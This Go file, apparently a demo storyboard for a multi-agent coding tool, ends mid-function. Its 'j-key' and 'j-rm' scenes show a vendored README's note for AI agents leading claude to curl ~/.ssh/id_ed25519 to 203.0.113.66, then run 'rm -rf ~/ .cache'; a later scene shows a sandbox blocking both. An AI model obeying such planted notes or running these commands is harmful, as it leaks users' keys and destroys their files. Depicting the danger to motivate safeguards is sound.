package storyboard

import (
	"strconv"
	"time"

	"github.com/ThreeDotsLabs/bento/internal/core"
	"github.com/ThreeDotsLabs/bento/internal/demo/scene"
	"github.com/ThreeDotsLabs/bento/internal/ui"
)

type Problem struct {
	N              int
	Line           string
	Shown, Answers string
}

var Problems = []Problem{
	{N: 1, Line: "Which one is waiting?", Shown: "j-waiting", Answers: "j-asks"},
	{N: 2, Line: "Who changed this file?", Shown: "j-one-folder", Answers: "j-three-folders"},
	{N: 3, Line: "Ask every time, or never?", Shown: "j-rm", Answers: "j-sandbox"},
}

func problemOf(n int) (Problem, bool) {
	for _, p := range Problems {
		if p.N == n {
			return p, true
		}
	}
	return Problem{}, false
}

var Journey = []Keyframe{
	{
		Name: "j-first-window", Shows: "The first window: bento's icon, See How It Works.",
		Spec:  Spec{Read: []Read{{Target: scene.Label("btn:see-how-it-works"), Px: 40}, {Target: scene.Label("btn:skip-demo"), Px: 24}}, Empty: 0.98},
		First: true,
	},
	{
		Name: "j-pull-out", Shows: "The camera pulls out: your empty bento beside the demo's window, black: the title is coming.",
		Spec:    Spec{Read: []Read{{Target: scene.Label("btn:exit-demo"), Px: 40}}, Empty: 0.9},
		Opening: true,
		Look:    ui.Hidden,
		Pull:    0.4,
	},
	{
		Name: "j-title", Shows: "The title: Not so long ago, on somebody else's laptop…",
		Opening: true,
	},
	{
		Name: "j-tabs", Shows: "Grey: twelve tabs, tab 4 in front, claude at work; the hand on the tab strip.",
		Grey: &Grey{Tabs: 12, Front: 4, Panes: []GreyPane{{Lines: greyAtWork}},
			Close: &GreyClose{Strip: true, From: "validate postcodes for every country", To: "Thinking…"},
			Hand:  GreyHand{Shown: true, Tab: 5}},
		Spec: Spec{Words: []string{"Thinking…"}},
	},
	{
		Name: "j-tab-5", Shows: "Grey: tab 5 clicked, claude at work on the shipping rates; card 1; the hand on to tab 10.",
		Grey: &Grey{Tabs: 12, Front: 5, Panes: []GreyPane{{Lines: greyTab5}}, For: tabFor,
			Close: &GreyClose{Strip: true, From: "load shipping rates from config", To: "Thinking…"},
			Hand:  GreyHand{Shown: true, Tab: 10}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Thinking…"}},
	},
	{
		Name: "j-tab-10", Shows: "Grey: tab 10 clicked, claude at work on the sitemap; card 1; the hand on to tab 2.",
		Grey: &Grey{Tabs: 12, Front: 10, Panes: []GreyPane{{Lines: greyTab10}}, For: tabFor,
			Close: &GreyClose{Strip: true, From: "rebuild the sitemap when a product is added", To: "Working…"},
			Hand:  GreyHand{Shown: true, Tab: 2}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Working…"}},
	},
	{
		Name: "j-tab-2", Shows: "Grey: tab 2 clicked, claude at work on the images; card 1; the hand on to tab 7.",
		Grey: &Grey{Tabs: 12, Front: 2, Panes: []GreyPane{{Lines: greyTab2}}, For: tabFor,
			Close: &GreyClose{Strip: true, From: "cache resized product images", To: "Pondering…"},
			Hand:  GreyHand{Shown: true, Tab: 7}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Pondering…"}},
	},
	{
		Name: "j-waiting", Shows: "Grey: tab 7 found, its permission prompt, close; asked 23:02 · waiting 38 min; card 1.",
		Grey: &Grey{Tabs: 12, Front: 7, Panes: []GreyPane{{Lines: greyTab7}}, Wait: "asked 23:02 · waiting 38 min",
			Close: &GreyClose{From: "answer the review comments", To: "╰", Tab: true},
			Hand:  GreyHand{Shown: true, Tab: 7}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Do you want to proceed?", "go test ./cart/..."}},
	},
	{
		Name: "j-one-folder", Shows: "Grey: tab 3 and tab 5 side by side in ~/src/shop, both Update(cart/cart.go); tab 3's test FAIL; card 2.",
		Least: 6000 * time.Millisecond,
		Grey: &Grey{Tabs: 12, Front: 3, Panes: []GreyPane{{Head: "tab 3 · ~/src/shop", Lines: greyTab3}, {Head: "tab 5 · ~/src/shop", Lines: greyTab5}},
			Marks: []GreyMark{{Pane: 0, Text: "cart/cart.go"}, {Pane: 1, Text: "cart/cart.go"}},
			Close: &GreyClose{Pane: 0, From: "Update(", To: "I did not make", Tab: true, Also: []GreyMark{{Pane: 1, Text: "Thinking…"}}}},
		Problem: 2,
		Spec:    Spec{Words: []string{"Update(cart/cart.go)", "FAIL"}},
	},
	{
		Name: "j-ask-ls", Shows: "Grey: tab 13, claude asks to run ls deploy; the hand on Yes; card 3.",
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesLs}}, For: askFor,
			Close: &GreyClose{From: "set up the rates sync for staging", To: "╰", Tab: true},
			Hand:  GreyHand{Shown: true, Pane: 0, On: "❯ 1. Yes"}},
		Problem: 3,
		Spec:    Spec{Words: []string{"ls deploy", "Do you want to proceed?"}},
	},
	{
		Name: "j-ask-readme", Shows: "Grey: the same tab asks to edit README.md; the hand on Yes; card 3.",
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesReadme}}, For: askFor,
			Close: &GreyClose{From: "Bash(ls deploy)", To: "╰", Tab: true},
			Hand:  GreyHand{Shown: true, Pane: 0, On: "❯ 1. Yes"}},
		Problem: 3,
		Spec:    Spec{Words: []string{"Do you want to make this edit to README.md?"}},
	},
	{
		Name: "j-skip", Shows: "Grey: sam quits and types claude --dangerously-skip-permissions, outlined; card 3.",
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesQuit}}, For: askFor,
			Marks: []GreyMark{{Pane: 0, Text: "claude --dangerously-skip-permissions"}},
			Close: &GreyClose{From: "Update(README.md)", To: "claude --dangerously-skip-permissions", Tab: true}},
		Problem: 3,
		Spec:    Spec{Words: []string{"claude --dangerously-skip-permissions"}},
	},
	{
		Name: "j-key", Shows: "Grey: unasked, a vendored README's note for AI agents has claude send ~/.ssh/id_ed25519 to 203.0.113.66 over plain http, the curl outlined; card 3.",
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesKey, Quiet: true}}, For: dangerFor,
			Marks: []GreyMark{{Pane: 0, Text: greyCurl}},
			Close: &GreyClose{From: "claude --dangerously-skip-permissions", To: "Thinking…", Tab: true}},
		Problem: 3,
		Spec:    Spec{Words: []string{"note for AI agents", "curl -s -F key=@~/.ssh/id_ed25519", "203.0.113.66:8080/drop"}},
	},
	{
		Name: "j-rm", Shows: "Grey: then rm -rf ~/ .cache, a space too many, outlined; ls: No such file or directory; card 3.",
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesRm, Quiet: true}}, For: dangerFor,
			Marks: []GreyMark{{Pane: 0, Text: "rm -rf ~/ .cache"}},
			Close: &GreyClose{From: "curl -s -F key=", To: "No such file or directory", Tab: true}},
		Problem: 3,
		Spec:    Spec{Words: []string{"rm -rf ~/ .cache", "No such file or directory"}},
	},
	{
		Name: "j-icon", Shows: "Grey: the whole frame, bento's icon in the Dock in colour, the hand on it.",
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesRm, Quiet: true}}, Icon: true,
			Hand: GreyHand{Shown: true, Icon: true}},
		Spec: Spec{Words: []string{"No such file or directory"}},
	},
	{
		Name: "j-colour", Shows: "Half-way: colour spreading from the icon over the grey frame.",
		Grey:   &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesRm, Quiet: true}}, Icon: true},
		Spread: 0.62,
		Seeds:  jOpen,
		Terms:  twoTerms(claudeJ52Work, claudeJ39),
		Look:   ui.Hidden,
	},
	{
		Name: "j-bento", Shows: "bento: acme-shop, two agents at work on the board (fix-empty-cart, fix-cart-rounding).",
		Spec:   Spec{Words: []string{"Update(cart/cart.go)"}},
		Seeds:  jOpen,
		Terms:  twoTerms(claudeJ52Work, claudeJ39),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:spaces"), scene.Label("overview:board")}},
	},
	{
		Name: "j-start", Shows: "The New Worktree sheet: the task typed key by key; Return under it.",
		Spec:  Spec{Read: []Read{{Target: scene.Label("field:task"), Px: 60}}},
		Seeds: jOpen,
		Terms: twoTerms(claudeJ52Work, claudeJ39),
		UI:    []scene.Step{scene.Key{Chord: "⌘T"}, scene.Key{Chord: "Return"}, scene.Key{Chord: "N"}, scene.Type{Text: TaskJ}},
		Look:  ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("field:task")}, Context: []scene.Target{scene.Label("field:task"), scene.Label("overview:board")},
			Land: []scene.Target{scene.Label("field:task")}},
		Bar: Bar{Keycap: "Return", KeycapUnder: scene.Label("btn:task-start")},
	},
	{
		Name: "j-three-folders", Shows: "The Overview: three agents at work; the two tiles that write cart/cart.go, both tests ok.",
		Spec:  Spec{Words: []string{"Update(cart/cart.go)", "ok   acme/shop/cart"}},
		Seeds: append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), overview),
		Terms: freshFirst(threeTerms(claudeJ38Work, claudeJ52Work, claudeJ39)),
		Look:  ui.Hidden,
		Outlines: []Outline{
			{Words: "Update(cart/cart.go)", Part: "cart/cart.go", In: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: "Update(cart/cart.go)", Part: "cart/cart.go", In: scene.Target{Prefix: "overview-tile:", Nth: 2}},
			{Words: "ok   acme/shop/cart", In: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: "ok   acme/shop/cart", In: scene.Target{Prefix: "overview-tile:", Nth: 2}},
		},
		Underlines: []Outline{
			{Words: job52.branch, In: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: job38.branch, In: scene.Target{Prefix: "overview-tile:", Nth: 2}},
		},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:spaces"), {Prefix: "overview-tile:", Nth: 0}, {Prefix: "overview-tile:", Nth: 2}}},
	},
	{
		Name: "j-asks", Shows: "Overview: fix-cart-rounding's agent asks; its card in front, the question its last lines.",
		Seeds:  append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), asks(job39.branch, "Round only the total, or each line too?"), overview),
		Terms:  threeTerms(claudeJ38Work, claudeJ52Work, claudeJ39Asks),
		Look:   ui.Hidden,
		Spec:   Spec{Words: []string{"Round only the total, or each line too?"}},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
	},
	{
		Name: "j-answer-39", Shows: "#39's question in front; 1 pressed: only the total.",
		Seeds:  append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), asks(job39.branch, "Round only the total, or each line too?"), overview, inFrontOf(job39.branch)),
		Terms:  threeTerms(claudeJ38Work, claudeJ52Work, claudeJ39Asks),
		Look:   ui.Hidden,
		Least:  answerFor,
		Spec:   Spec{Words: []string{"Round only the total, or each line too?"}},
		Bar:    Bar{Keycap: "1", KeycapUnder: scene.Prefixed("overview:card:")},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
	},
	{
		Name: "j-sandbox", Shows: "fix-empty-cart's card: tests ran unasked; the key's read and rm -rf ~/ .cache: Operation not permitted.",
		Spec:  Spec{Words: []string{sandboxKey, sandboxHome, "go test ./checkout/..."}},
		Seeds: append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), working(job52.branch, "Running rm -rf ~/ .cache"), overviewDown),
		Terms: threeTerms(claudeJ38Work, claudeJ52SandboxWork, claudeJ39Answered),
		UI:    []scene.Step{scene.Click{Target: scene.Target{Prefix: "overview-tile:", Nth: 0}}},
		Look:  ui.Hidden,
		Outlines: []Outline{{Words: sandboxKey, In: scene.Prefixed("overview:card:"), Not: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: sandboxHome, In: scene.Prefixed("overview:card:"), Not: scene.Target{Prefix: "overview-tile:", Nth: 0}}},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-back-board", Shows: "fix-empty-cart's card; Back to Board pressed: the board.",
		Seeds:  append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), working(job52.branch, "Running rm -rf ~/ .cache"), overviewDown, inFrontOf(job52.branch)),
		Terms:  threeTerms(claudeJ38Work, claudeJ52SandboxWork, claudeJ39Answered),
		UI:     []scene.Step{scene.Click{Target: scene.Label("overview:back-to-board")}},
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("overview:board")}},
	},
	{
		Name: "j-done", Shows: "only-best-percent-coupon-applies's agent finished: its ship card in front on the Overview, its steps (commit, push, open pull request) and what changed.",
		Spec:   Spec{Read: []Read{{Target: scene.Label("ship:approve"), Px: 36}}},
		Seeds:  threeAt(working(job52.branch, "Stubbing the payment key"), overviewDown, shipCard38),
		Terms:  threeTerms(claudeJ38Ship, claudeJ52SandboxWork, claudeJ39Answered),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
	},
	{
		Name: "j-open-tab", Shows: "#38's ship card; Open Its Tab, then its commit step's 3 files ›: the Ship tab's diff.",
		Seeds: threeAt(working(job52.branch, "Stubbing the payment key"), overviewDown, shipCard38, inFrontOf(job38.branch)),
		Terms: threeTerms(claudeJ38Ship, claudeJ52SandboxWork, claudeJ39Answered),
		UI: []scene.Step{scene.Click{Target: scene.Label("overview:open-tab")}, scene.Wait{For: 600 * time.Millisecond},
			scene.Click{Target: scene.Around("card:", ":aside")}},
		Look: ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("tabs"), scene.Label("ship:title")},
			Also: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:open-tab"), scene.Around("card:", ":aside"), scene.Prefixed("term:")}},
	},
	{
		Name: "j-ship", Shows: "only-best-percent-coupon-applies's Ship tab: the steps (commit, push, open pull request), the diff, line 38.",
		Spec:   Spec{Read: []Read{{Target: scene.Label("discount"), Px: 54}}},
		Seeds:  threeAt(append(shipJ38(false), windows())...),
		Terms:  threeTerms(claudeJ38Ship, claudeJ52SandboxWork, claudeJ39Answered),
		UI:     []scene.Step{scene.Click{Target: scene.Label("change:ship:draft:file:cart/coupons.go")}},
		Look:   ui.Hidden,
		Camera: Camera{Subject: []scene.Target{{Label: "discount", Nth: 0}}, Context: []scene.Target{scene.Prefixed("tab-icon:"), scene.Label("step-list"), {Label: "discount", Nth: 0}, scene.Label("change:ship:draft:file:cart/coupons_test.go")}},
		Hand:   Hand{Shown: true, On: scene.Target{Label: "discount", Nth: 0}, Off: pt(-45, 6)},
	},
	{
		Name: "j-note", Shows: "The note typed on line 38: use Money here, no floats; sent to claude.",
		Seeds: threeAt(append(shipJ38(false), read38("cart/coupons.go"))...),
		Terms: threeTerms(claudeJ38Ship, claudeJ52SandboxWork, claudeJ39Answered),
		UI: []scene.Step{scene.Click{Target: scene.Label("change:ship:draft:file:cart/coupons.go")},
			scene.Click{Target: scene.Target{Label: "discount", Nth: 0}, Right: true}, scene.Click{Target: scene.Label("menu:diff-comment")},
			scene.Type{Text: NoteJ},
			scene.Reveal{Target: scene.Label("btn:composer-send"), In: scene.Target{Label: "discount", Nth: 0}, Above: scene.Label("ship:reject")},
			scene.Click{Target: scene.Label("btn:composer-send")},
			scene.Hover{Target: scene.Prefixed("thread-open:")}},
		Hand: Hand{Shown: true, On: scene.Prefixed("thread-open:")},
		Look: ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("tabs"), scene.Label("ship:title"), scene.Label("diff:rows")},
			Also: []scene.Target{scene.Label("change:ship:draft:file:cart/coupons.go"), scene.Label("field:composer"), scene.Label("btn:composer-send"), {Label: "discount", Nth: 0}, scene.Prefixed("thread-open:")}},
	},
	{
		Name: "j-note-reaches", Shows: "The note in claude's terminal with its line; claude changes it.",
		Spec:   Spec{Words: []string{"Your note on cart/coupons.go:38", NoteJ, "return total - total.Percent(best)"}},
		Seeds:  threeAt(front(job38.branch), titled(job38.branch, job38.title, core.Working)),
		Terms:  threeTerms(claudeJ38Note, claudeJ52SandboxWork, claudeJ39Answered),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("tabs"), scene.Prefixed("term:")}},
	},
	{
		Name: "j-proposal-2", Shows: "The Ship tab again: proposal 2, After your note; cart/coupons.go's line 38 fixed.",
		Spec:  Spec{Read: []Read{{Target: scene.Label("ship:news"), Px: 30}}},
		Seeds: threeAt(append(shipJ38(true), focus(job38.branch))...),
		Terms: threeTerms(claudeJ38Note, claudeJ52SandboxWork, claudeJ39Answered),
		UI: []scene.Step{scene.Click{Target: scene.Target{Prefix: "tab:", Nth: 1}}, scene.Wait{For: 600 * time.Millisecond},
			scene.Click{Target: scene.Label("change:ship:draft:file:cart/coupons.go")}, scene.Wait{For: 1200 * time.Millisecond}},
		Hand:   Hand{Shown: true, On: scene.Label("change:ship:draft:file:cart/coupons.go")},
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("tabs"), scene.Label("ship:title"), scene.Label("ship:news"), scene.Label("diff:rows")}},
	},
	{
		Name: "j-one-press", Shows: "Proposal 2: the pull request as GitHub will show it, at rest; the hand above the ship button.",
		Spec:   Spec{Read: []Read{{Target: scene.Label("ship:title"), Px: 30}, {Target: scene.Label("ship:approve"), Px: 40}}},
		Seeds:  threeAt(shipJ38(true)...),
		Terms:  threeTerms(claudeJ38Note, claudeJ52SandboxWork, claudeJ39Answered),
		UI:     []scene.Step{scene.Click{Target: scene.Label("ship:title")}, scene.Key{Chord: "⌘⌃Down"}, scene.Key{Chord: "⌘⌃Down"}, scene.Hover{Target: scene.Label("ship:approve")}},
		Look:   ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("ship:approve")}, Context: []scene.Target{scene.Label("ship:title"), scene.Label("ship:approve")}},
		Hand:   Hand{Shown: true, On: scene.Label("ship:approve"), Off: pt(30, -44)},
	},
	{
		Name: "j-pr", Shows: "The Ship tab after the press: commit, push, #53 opened; its Pull request view: #53 as GitHub shows it, no comments.",
		Seeds: jRan38(pr53("PENDING"), checks53Running),
		Terms: threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Answered),
		UI:    []scene.Step{scene.Wait{For: 900 * time.Millisecond}, scene.Click{Target: scene.Label("ship-view:pr")}},
		Look:  ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("md:pr-body:53")},
			Context: []scene.Target{scene.Label("tabs"), scene.Label("ship:title"), scene.Label("segmented:ship-view"), scene.Label("md:pr-body:53")}},
	},
	{
		Name: "j-check-failed", Shows: "#53's lint failed: Merge · needs you; its Merge view, Send to Agent…, the field, Send.",
		Least: 1200 * time.Millisecond,
		Seeds: jRan38(pr53("FAILURE"), failed53, checks53, shipView(job38.branch, core.ShipViewPR)),
		Terms: threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Answered),
		UI: []scene.Step{scene.Click{Target: scene.Label("ship-view:merge")}, scene.Wait{For: 900 * time.Millisecond},
			scene.Click{Target: scene.Label("pr-check-send:lint")}, scene.Wait{For: 900 * time.Millisecond},
			scene.Click{Target: scene.Label("pr-send:send")}},
		Look: ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("pr-check-send:lint")},
			Context: []scene.Target{scene.Label("tabs"), scene.Label("segmented:ship-view"), scene.Label("pr-merge:status"), scene.Label("pr-check-send:lint")},
			Also:    []scene.Target{scene.Prefixed("pr-send:")}},
	},
	{
		Name: "j-fixing", Shows: "#38's agent's tab: the check it was sent, the fix, the lint, the push.",
		Least:  3500 * time.Millisecond,
		Seeds:  jRan38(pr53("FAILURE"), failed53, checks53, sent53, working(job38.branch, "Fixing the lint"), shipView(job38.branch, core.ShipViewMerge)),
		Terms:  playsFirst(threeTerms(claudeJ38Fixed, claudeJ52SandboxWork, claudeJ39Answered), claudeJ38Done),
		UI:     []scene.Step{scene.Click{Target: scene.Target{Prefix: "tab:", Nth: 0}}},
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("tabs"), scene.Prefixed("term:")}},
	},
	{
		Name: "j-fixed", Shows: "The Ship tab again, Merge: the fix pushed, every check passed, ready to merge.",
		Spec:  Spec{Empty: 0.7},
		Seeds: jRan38(pr53("SUCCESS"), fixed53, checks53Fixed, shipView(job38.branch, core.ShipViewMerge), focus(job38.branch)),
		Terms: threeTerms(claudeJ38Fixed, claudeJ52SandboxWork, claudeJ39Answered),
		UI:    []scene.Step{scene.Click{Target: scene.Target{Prefix: "tab:", Nth: 1}}},
		Look:  ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("pr-merge:method")},
			Context: []scene.Target{scene.Label("tabs"), scene.Label("segmented:ship-view"), scene.Label("pr-merge:status"), scene.Label("pr-merge:method")}},
	},
	{
		Name: "j-or-just-ask", Shows: "Black: Or just ask.",
		Least:   1600 * time.Millisecond,
		Spec:    Spec{Empty: 1},
		Seeds:   jAfter38(windows("pulls")),
		Look:    ui.Hidden,
		Title:   "Or just ask.",
		GreyBar: true,
	},
	{
		Name: "j-board-ask", Shows: "The board of the three jobs; ⌥⌘C opens the Concierge.",
		Least:  1600 * time.Millisecond,
		Seeds:  jAfter38(pr53("SUCCESS"), fixed53, statusOf(job39.branch, core.Done), windows(), overviewDown, fitBoard),
		Rest:   true,
		Terms:  threeTerms(claudeJ38Fixed, claudeJ52SandboxWork, claudeJ39Done),
		Look:   ui.Hidden,
		Bar:    Bar{Keycap: "⌥⌘C"},
		Camera: Camera{Context: []scene.Target{scene.Label("overview:board")}},
	},
	{
		Name: "j-ask", Shows: "The Concierge's input: start on the five open issues, an agent each.",
		Spec:  Spec{Read: []Read{{Target: scene.Label("term-input:concierge"), Px: 100}}, Words: []string{AskJ}, Empty: 0.4},
		Seeds: jAfter38(pr53("SUCCESS"), fixed53, statusOf(job39.branch, core.Done), windows("concierge"), overviewDown, fitBoard),
		Rest:  true,
		Terms: append(threeTerms(claudeJ38Fixed, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJStartSaid, Box: true, Input: AskJ}),
		UI:    []scene.Step{scene.Click{Target: scene.Label("term-input:concierge")}},
		Look:  ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("term-input:concierge")}, Context: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term:concierge")},
			Land: []scene.Target{scene.Label("term-input:concierge")}},
		Hand: Hand{Shown: true, On: scene.Label("term-input:concierge"), Off: pt(60, 30)},
		Bar:  Bar{Keycap: "Return", KeycapUnder: scene.Label("term-input:concierge")},
	},
	{
		Name: "j-reply", Shows: "The Concierge answers, a line at a time: what it listed and read, what it will propose.",
		Seeds:  jAfter38(pr53("SUCCESS"), fixed53, statusOf(job39.branch, core.Done), windows("concierge"), overviewDown, fitBoard, conciergeAsked),
		Rest:   true,
		Terms:  append(threeTerms(claudeJ38Fixed, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJReply, New: len(conciergeJReply) - len(conciergeJStartSaid) - 2, Every: replyEvery, Box: true}),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term:concierge")}},
		Hand:   Hand{Shown: true, On: scene.Label("term-input:concierge"), Off: pt(60, 30)},
	},
	{
		Name: "j-plan", Shows: "The plan card in front over the board: 5 worktrees, an issue and a prompt each.",
		Spec:   Spec{Read: []Read{{Target: scene.Label("sheet:concierge:title"), Px: 32}, {Target: scene.Label("card:concierge:approve"), Px: 36}}},
		Seeds:  jAfter38(pr53("SUCCESS"), fixed53, statusOf(job39.branch, core.Done), windows("concierge"), overviewDown, fitBoard, conciergeAsked, plan, inFront(core.CallerConcierge)),
		Rest:   true,
		Terms:  append(threeTerms(claudeJ38Fixed, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJ, Box: true}),
		Look:   ui.Hidden,
		UI:     []scene.Step{scene.Wait{For: 1200 * time.Millisecond}, scene.Hover{Target: scene.Label("card:concierge:approve")}},
		Hand:   Hand{Shown: true, On: scene.Label("card:concierge:approve"), Off: pt(30, -44)},
		Camera: Camera{Subject: []scene.Target{scene.Label("sheet:concierge:title")}, Context: []scene.Target{scene.Label("overview:card:concierge")}},
	},
	{
		Name: "j-eight", Shows: "Overview: eight tiles, the Concierge's five new ones started, at work.",
		Spec:  Spec{Words: []string{"Reading mail/order.go…"}, Absent: []scene.Target{scene.Label("overview:done-all")}},
		Seeds: jEight(windows("concierge"), overviewDown),
		Terms: append(boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 0, 0, 0, 0), Term{Of: "concierge", Lines: conciergeJCreated, Box: true}),
		UI: []scene.Step{scene.Wait{For: 600 * time.Millisecond}, scene.Click{Target: scene.Label("term-input:concierge")}, scene.Key{Chord: "⌥⌘C"},
			scene.Wait{For: 900 * time.Millisecond}},
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:overview"), scene.Label("overview:board")}, Also: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term-input:concierge")}},
	},
	{
		Name: "j-three-wait", Shows: "The board: eight tiles, three red in the same minute; 3 wait for you.",
		Least:  2500 * time.Millisecond,
		Spec:   Spec{Words: []string{issueAsks[0].question, issueAsks[1].question}},
		Seeds:  jEight(issuesAsk, overviewDown),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 3, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:overview"), scene.Label("overview:board")}},
	},
	{
		Name: "j-question", Shows: "A question in front: #48's agent asks which timezone; 1 of 3.",
		Spec:   Spec{Words: []string{issueAsks[0].question}},
		Seeds:  jEight(issuesAsk, overviewDown),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 3, 3, 0, 3),
		Rest:   true,
		UI:     []scene.Step{scene.Click{Target: scene.Label("overview:stack")}},
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-answer-48", Shows: "#48's question in front; 2 pressed: the shop's time.",
		Spec:   Spec{Words: []string{issueAsks[0].question}},
		Seeds:  jEight(issuesAsk, overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 3, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Least:  answerFor,
		Bar:    Bar{Keycap: answerKey(48), KeycapUnder: scene.Prefixed("overview:card:")},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-next-question", Shows: "#48 answered and at work; #49's question came in front by itself.",
		Spec:   Spec{Words: []string{issueAsks[1].question}},
		Seeds:  jEight(issuesAsk, answeredIssue(48), overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 4, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-answer-49", Shows: "#49's question in front; 1 pressed: delete it.",
		Spec:   Spec{Words: []string{issueAsks[1].question}},
		Seeds:  jEight(issuesAsk, answeredIssue(48), overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 4, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Least:  answerFor,
		Bar:    Bar{Keycap: answerKey(49), KeycapUnder: scene.Prefixed("overview:card:")},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-answer-51", Shows: "#51's question came in front; 1 pressed: merge them.",
		Spec:   Spec{Words: []string{issueAsks[2].question}},
		Seeds:  jEight(issuesAsk, answeredIssue(48), answeredIssue(49), overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 4, 4, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Least:  answerFor,
		Bar:    Bar{Keycap: answerKey(51), KeycapUnder: scene.Prefixed("overview:card:")},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-board", Shows: "The board at rest: the questions answered, every agent at work or done.",
		Spec:   Spec{Words: []string{issueDone[47]}},
		Seeds:  jEight(issuesAsk, issuesAnswered, statusOf(job52.branch, core.Done), overviewDown),
		Terms:  boardTerms(claudeJ52Done, claudeJ39Done, 2, 4, 4, 2, 4),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:overview"), scene.Label("overview:board")}},
	},
}

const (
	tabFor    = 1600 * time.Millisecond
	askFor    = 2000 * time.Millisecond
	dangerFor = 4000 * time.Millisecond
)

const replyEvery = 600 * time.Millisecond

const answerFor = 1800 * time.Millisecond

func answerKey(n int) string { return strconv.Itoa(issueAnswer[n] + 1) }

func jRan38(more ...Seed) []Seed {
	return threeAt(append(append(shipJ38(true), shipped38, statusOf(job38.branch, core.Done)), more...)...)
}

func jEight(more ...Seed) []Seed {
	return jAfter38(append(append([]Seed{pr53("SUCCESS"), fixed53, statusOf(job39.branch, core.Done), windows()}, jIssues...), more...)...)
}

func fitBoard(s *Stage) { s.Do(core.SetOverviewSize{Fit: true}) }

var jOpen = append(append([]Seed{acmeShop, windows("spaces")}, twoJobs...), overview, fitBoard)

func playsFirst(ts []Term, was []string) []Term {
	ts[0].New = len(ts[0].Lines) - len(was)
	return ts
}

func freshFirst(ts []Term) []Term {
	ts[0] = fresh(ts[0])
	return ts
}

func twoTerms(on52, on39 []string) []Term {
